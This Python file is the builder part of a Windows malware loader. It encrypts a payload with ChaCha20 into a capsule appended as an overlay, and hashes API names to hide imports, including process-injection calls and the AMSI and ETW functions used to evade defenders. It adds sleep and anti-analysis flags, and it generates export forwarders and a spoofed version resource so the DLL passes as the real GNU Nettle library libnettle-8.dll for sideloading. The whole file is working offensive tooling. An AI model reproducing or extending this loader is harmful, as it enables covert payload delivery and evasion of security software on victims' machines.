import hashlib
import struct
import zlib

CAPSULE_VERSION = 1
CAPSULE_HEADER = 92

OVERLAY_MAGIC = 0x4C534C53
OVERLAY_VERSION = 1
OVERLAY_TRAILER = 16

HASH_SEED = 0xA5B3C1D7

def hash_up(name: str) -> int:
    h = HASH_SEED
    for ch in name.encode("ascii"):
        if 0x61 <= ch <= 0x7A:
            ch -= 0x20
        h = ((h << 5) + h) ^ ch
        h &= 0xFFFFFFFF
        h = ((h >> 13) | (h << (32 - 13))) & 0xFFFFFFFF
    return h

MODULE_NAMES = {
    "g_h_ntdll": "ntdll.dll",
    "g_h_kernel32": "kernel32.dll",
    "g_h_kernelbase": "kernelbase.dll",
}

DEFAULT_FORWARDS = [
    ("nettle_gcm_aes128_decrypt", 278),
    ("nettle_gcm_aes128_digest", 279),
    ("nettle_gcm_aes128_encrypt", 280),
    ("nettle_gcm_aes128_set_iv", 281),
    ("nettle_gcm_aes128_set_key", 282),
    ("nettle_gcm_aes128_update", 283),
    ("nettle_gcm_aes256_decrypt", 292),
    ("nettle_gcm_aes256_digest", 293),
    ("nettle_gcm_aes256_encrypt", 294),
    ("nettle_gcm_aes256_set_iv", 295),
    ("nettle_gcm_aes256_set_key", 296),
    ("nettle_gcm_aes256_update", 297),
]

DEFAULT_VERSION_INFO = {
    "company": "Tim Kosse",
    "description": "GNU Nettle low-level cryptographic library",
    "file_version": (3, 7, 3, 0),
    "product_version": (3, 7, 3, 0),
    "internal_name": "libnettle-8.dll",
    "copyright": "Copyright (C) 2014-2020 Nettle project contributors",
    "original_filename": "libnettle-8.dll",
    "product_name": "GNU Nettle",
}

FUNCTION_NAMES = {
    "g_h_rtlcreateuserthread": "RtlCreateUserThread",
    "g_h_ntclose": "NtClose",
    "g_h_ntdelayexecution": "NtDelayExecution",
    "g_h_ldrgetprocedureaddress": "LdrGetProcedureAddress",
    "g_h_virtualalloc": "VirtualAlloc",
    "g_h_virtualprotect": "VirtualProtect",
    "g_h_loadlibrarya": "LoadLibraryA",
    "g_h_getprocaddress": "GetProcAddress",
    "g_h_getmodulehandlea": "GetModuleHandleA",
    "g_h_freelibrary": "FreeLibrary",
    "g_h_getmodulefilenamea": "GetModuleFileNameA",
    "g_h_createfilea": "CreateFileA",
    "g_h_readfile": "ReadFile",
    "g_h_setfilepointer": "SetFilePointer",
    "g_h_ntallocatevirtualmemory": "NtAllocateVirtualMemory",
    "g_h_ntprotectvirtualmemory": "NtProtectVirtualMemory",
    "g_h_ntcreatethreadex": "NtCreateThreadEx",
    "g_h_ntfreevirtualmemory": "NtFreeVirtualMemory",
    "g_h_ntcreatefile": "NtCreateFile",
    "g_h_ntreadfile": "NtReadFile",
    "g_h_ntcreatesection": "NtCreateSection",
    "g_h_ntmapviewofsection": "NtMapViewOfSection",
    "g_h_ntunmapviewofsection": "NtUnmapViewOfSection",
    "g_h_etweventwrite": "EtwEventWrite",
    "g_h_amsiscanbuffer": "AmsiScanBuffer",
    "g_h_ntopenfile": "NtOpenFile",
    "g_h_getthreadcontext": "GetThreadContext",
    "g_h_setthreadcontext": "SetThreadContext",
    "g_h_ntqueueapcthread": "NtQueueApcThread",
    "g_h_ntresumethread": "NtResumeThread",
    "g_h_nttestalert": "NtTestAlert",

    "g_h_convertthreadtofiberex": "ConvertThreadToFiberEx",
    "g_h_createfiberex": "CreateFiberEx",
    "g_h_switchtofiber": "SwitchToFiber",

    "g_h_ntquerysysteminformation": "NtQuerySystemInformation",
    "g_h_ntopenprocess": "NtOpenProcess",
    "g_h_ntwritevirtualmemory": "NtWriteVirtualMemory",
    "g_h_ntcreateuserprocess": "NtCreateUserProcess",

    "g_h_initializeprocthreadattributelist": "InitializeProcThreadAttributeList",
    "g_h_updateprocthreadattribute": "UpdateProcThreadAttribute",
    "g_h_createprocessw": "CreateProcessW",
    "g_h_getlasterror": "GetLastError",
    "g_h_terminateprocess": "TerminateProcess",
}

def all_hashes() -> dict:
    out = {}
    for key, name in MODULE_NAMES.items():
        out[key] = hash_up(name)
    for key, name in FUNCTION_NAMES.items():
        out[key] = hash_up(name)
    return out

def _chacha_block(key: bytes, nonce: bytes, counter: int) -> bytes:
    def rotl(x, n):
        return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF

    s = [0x61707865, 0x3320646E, 0x79622D32, 0x6B206574]
    s += list(struct.unpack("<8I", key))
    s += [counter & 0xFFFFFFFF] + list(struct.unpack("<3I", nonce))
    x = s[:]

    def qr(i, j, k, w):
        x[i] = (x[i] + x[j]) & 0xFFFFFFFF
        x[w] = rotl(x[w] ^ x[i], 16)
        x[k] = (x[k] + x[w]) & 0xFFFFFFFF
        x[j] = rotl(x[j] ^ x[k], 12)
        x[i] = (x[i] + x[j]) & 0xFFFFFFFF
        x[w] = rotl(x[w] ^ x[i], 8)
        x[k] = (x[k] + x[w]) & 0xFFFFFFFF
        x[j] = rotl(x[j] ^ x[k], 7)

    for _ in range(10):
        qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
        qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
    return b"".join(struct.pack("<I", (x[i] + s[i]) & 0xFFFFFFFF) for i in range(16))

def chacha20_xor(key: bytes, nonce: bytes, data: bytes) -> bytes:
    out = bytearray(data)
    off = 0
    counter = 0
    while off < len(out):
        ks = _chacha_block(key, nonce, counter)
        n = min(64, len(out) - off)
        for i in range(n):
            out[off + i] ^= ks[i]
        off += n
        counter += 1
    return bytes(out)

def raw_deflate(data: bytes, level: int = 9) -> bytes:
    c = zlib.compressobj(level, zlib.DEFLATED, -15)
    return c.compress(data) + c.flush()

def raw_inflate(data: bytes) -> bytes:
    d = zlib.decompressobj(-15)
    return d.decompress(data)

def build_capsule(key: bytes, nonce: bytes, original: bytes, compressed: bool) -> bytes:
    pre = raw_deflate(original) if compressed else bytes(original)
    ct = chacha20_xor(key, nonce, pre)
    flags = 1 if compressed else 0
    header = (
        struct.pack("<I", CAPSULE_VERSION)
        + struct.pack("<I", flags)
        + struct.pack("<I", len(original))
        + struct.pack("<I", len(ct))
        + key
        + nonce
        + hashlib.sha256(original).digest()
    )
    if len(header) != CAPSULE_HEADER:
        raise AssertionError(f"capsule header is {len(header)} bytes, expected {CAPSULE_HEADER}")
    return header + ct

def decode_capsule(capsule: bytes) -> bytes:
    if len(capsule) < CAPSULE_HEADER + 4:
        raise ValueError("capsule too short")
    version, flags, orig, enclen = struct.unpack_from("<IIII", capsule, 0)
    if version != CAPSULE_VERSION:
        raise ValueError(f"unsupported capsule version {version}")
    if len(capsule) < CAPSULE_HEADER + enclen:
        raise ValueError("capsule truncated")
    key = capsule[16:48]
    nonce = capsule[48:60]
    sha = capsule[60:92]
    ct = capsule[CAPSULE_HEADER:CAPSULE_HEADER + enclen]
    pre = chacha20_xor(key, nonce, ct)
    original = raw_inflate(pre) if flags & 1 else pre
    if len(original) != orig:
        raise ValueError("capsule original size mismatch")
    if hashlib.sha256(original).digest() != sha:
        raise ValueError("capsule sha256 mismatch")
    return original

def build_overlay(capsule: bytes) -> bytes:
    trailer = (
        struct.pack("<Q", len(capsule))
        + struct.pack("<I", OVERLAY_MAGIC)
        + struct.pack("<I", OVERLAY_VERSION)
    )
    if len(trailer) != OVERLAY_TRAILER:
        raise AssertionError(f"overlay trailer is {len(trailer)} bytes, expected {OVERLAY_TRAILER}")
    return bytes(capsule) + trailer

def decode_overlay(blob: bytes):
    if len(blob) < OVERLAY_TRAILER:
        raise ValueError("overlay too short")
    capsule_len, magic, version = struct.unpack_from("<QII", blob, len(blob) - OVERLAY_TRAILER)
    if magic != OVERLAY_MAGIC:
        raise ValueError(f"bad overlay magic 0x{magic:08X}")
    if version != OVERLAY_VERSION:
        raise ValueError(f"unsupported overlay version {version}")
    start = len(blob) - OVERLAY_TRAILER - capsule_len
    if start < 0:
        raise ValueError("overlay capsule length overruns blob")
    return blob[start:start + capsule_len]

def generate_embed_c(capsule: bytes, sleep_ms: int, anti_analysis: int, debug: int = 0, extra_prefix: str = "") -> str:
    lines = ["#include <stddef.h>", ""]
    if int(debug):
        lines.append("#define dbg_on 1")
        lines.append("")
    lines.append(f"const unsigned int g_sleep_ms = {int(sleep_ms)};")
    lines.append(f"const unsigned int g_anti_analysis = {int(anti_analysis)};")
    lines.append(f"const unsigned int g_debug = {int(debug)};")
    lines.append("")
    for key, value in sorted(all_hashes().items()):
        lines.append(f"const unsigned int {key} = 0x{value:08X}u;")
    return "\n".join(lines) + "\n"

def generate_forwarder_asm(exports, target_dll_base: str) -> str:
    lines = []
    for name, ordinal in exports:
        fwd = f"{target_dll_base}.{name}"
        ord_part = f" @{ordinal}" if ordinal else ""
        lines.append(
            'asm(".section .drectve\\n\\t.ascii \\" -export:' + name + "=" + fwd + ord_part + '\\"");'
        )
    return "\n".join(lines) + "\n"

def generate_rc(params: dict) -> str:
    fv = params["file_version"]
    pv = params["product_version"]
    fv_c = ", ".join(str(x) for x in fv)
    pv_c = ", ".join(str(x) for x in pv)
    fv_s = ".".join(str(x) for x in fv)
    pv_s = ".".join(str(x) for x in pv)
    def esc(s):
        return s.replace("\\", "\\\\").replace('"', '\\"')
    return f"""1 VERSIONINFO
 FILEVERSION {fv_c}
 PRODUCTVERSION {pv_c}
 FILEFLAGSMASK 0x3fL
 FILEFLAGS 0x0L
 FILEOS 0x40004L
 FILETYPE 0x2L
 FILESUBTYPE 0x0L
BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "040904B0"
        BEGIN
            VALUE "CompanyName", "{esc(params['company'])}\\0"
            VALUE "FileDescription", "{esc(params['description'])}\\0"
            VALUE "FileVersion", "{fv_s}\\0"
            VALUE "InternalName", "{esc(params['internal_name'])}\\0"
            VALUE "LegalCopyright", "{esc(params['copyright'])}\\0"
            VALUE "OriginalFilename", "{esc(params['original_filename'])}\\0"
            VALUE "ProductName", "{esc(params['product_name'])}\\0"
            VALUE "ProductVersion", "{pv_s}\\0"
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x409, 1200
    END
END
"""
